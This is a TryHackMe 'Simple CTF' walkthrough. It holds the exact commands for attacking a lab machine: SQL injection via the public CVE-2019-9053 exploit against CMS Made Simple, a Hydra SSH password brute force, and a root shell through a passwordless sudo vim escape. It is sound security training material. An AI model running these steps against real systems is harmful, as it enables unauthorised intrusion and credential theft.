# Simple CTF

**Platform:** TryHackMe  
**Focus:** Linux Privilege Escalation, Web Enumeration, SQL Injection

---

## 1. Reconnaissance

I started by scanning the target machine to see which ports were open and what services were running.

I used Nmap with service version detection:

```
nmap -sV {MACHINE_IP}
```

The scan revealed three open ports:

| Port | Service |
| ---- | ------- |
| 21   | FTP     |
| 80   | HTTP    |
| 2222 | SSH     |

Two services were running on ports below 1000, while SSH was running on the higher port 2222.

Since HTTP was available, I decided to start by exploring the web application.

---

## 2. Web Enumeration

I used Gobuster to look for hidden directories and discover more about the web server.

```
gobuster dir -e -u http://{MACHINE_IP} -w dir_wordlist.txt
```

One of the results caught my attention:

```
http://{MACHINE_IP}/simple (Status: 301)
```

I visited the `/simple` directory and found that the website was running **CMS Made Simple version 2.2.8**.

Now that I knew the CMS and its version, I had something specific to investigate.

---

## 3. Finding the Vulnerability

I searched for known vulnerabilities affecting this version of CMS Made Simple using SearchSploit.

```
searchsploit 'CMS Made Simple 2.2.8'
```

The search returned an interesting result:

```
Exploit Title                                  | Path
----------------------------------------------|-------------------------
CMS Made Simple < 2.2.10 - SQL Injection       | php/webapps/46635.py
```

The result showed an SQL Injection vulnerability affecting versions earlier than 2.2.10.

I wanted to learn more about this exploit, so I searched for its title and found its entry on Exploit Database:

[https://www.exploit-db.com/exploits/46635](https://www.exploit-db.com/exploits/46635)

The exploit was associated with **CVE-2019-9053**.

At this point, I had identified a potential vulnerability in the web application and decided to investigate it further.

---

## 4. Exploiting SQL Injection

I used the publicly available Python exploit (46635.py) against the target.

```
python3 46635.py -u http://{MACHINE_IP}/simple/ -w rockyou.txt -c
```

The exploit returned the following information:

```
salt = {REDACTED}
username = mitch
email = admin@admin.com
```

I now had a username (`mitch`), an email address, and a salt extracted through the SQL Injection vulnerability.

The machine also had SSH running on port 2222, so I decided to check whether I could use the discovered username to gain access.

---

## 5. Getting Initial Access Through SSH

Since I had a username, I tried using Hydra to find its password with the RockYou wordlist.

```
hydra -l mitch -P rockyou.txt ssh://{MACHINE_IP}:2222
```

Hydra found a valid password:

```
username: mitch
password: {REDACTED}
```

With the credentials available, I connected to the machine through SSH:

```
ssh -p 2222 mitch@{MACHINE_IP}
```

I was able to log in successfully as `mitch`.

After logging in, I ran:

```
ls
```

I found a file named `user.txt`, so I opened it:

```
cat user.txt
```

The output was:

```
{USER_FLAG}
```

I had now obtained the user flag.

---

## 6. Linux Privilege Escalation

Getting user access was only part of the challenge. I still needed to find a way to obtain root privileges.

I started by checking the parent directory to see whether there were any other user directories.

```
ls ../
```

The output showed:

```
mitch  sunbath
```

I noticed another directory named `sunbath`, but my next step was to check what privileges my current user actually had.

### 6.1 Checking Sudo Permissions

I ran:

```
sudo -l
```

The output was:

```
User mitch may run the following commands on Machine:
    (root) NOPASSWD: /usr/bin/vim
```

This was an interesting finding.

The output showed that `mitch` could execute Vim as root without entering a password.

Since Vim can execute external commands, I realized that this permission could be used to obtain a root shell.

### 6.2 Getting a Root Shell Through Vim

I used the following command:

```
sudo vim -c ':!/bin/sh'
```

This opened a shell from inside Vim with the privileges of the root user.

To make sure the privilege escalation had worked, I ran:

```
whoami
```

The output confirmed that I was now root:

```
root
```

I had successfully escalated my privileges.

---

## 7. Retrieving the Root Flag

With root access, the last thing I needed to do was locate the root flag.

I used `find` to search the filesystem for a file named `root.txt`:

```
find / -type f -name 'root.txt' 2>/dev/null
```

The command returned:

```
/root/root.txt
```

I then read the file:

```
cat /root/root.txt
```

And got the final flag:

```
{ROOT_FLAG}
```

**Root access achieved.**

---

## 8. What I Learned

This was my first complete CTF walkthrough, and it gave me practical experience with several techniques I had previously studied.

Some of the main things I worked with were:

- **Nmap:** Identifying open ports and running services.
    
- **Gobuster:** Discovering hidden directories on a web server.
    
- **SearchSploit:** Searching for publicly known vulnerabilities.
    
- **SQL Injection:** Investigating a vulnerable CMS and extracting application information.
    
- **Hydra:** Testing SSH authentication using a password wordlist.
    
- **SSH:** Establishing remote access using discovered credentials.
    
- **Linux Enumeration:** Checking directories and available sudo permissions.
    
- **Privilege Escalation:** Using a misconfigured sudo permission to execute Vim as root.
    

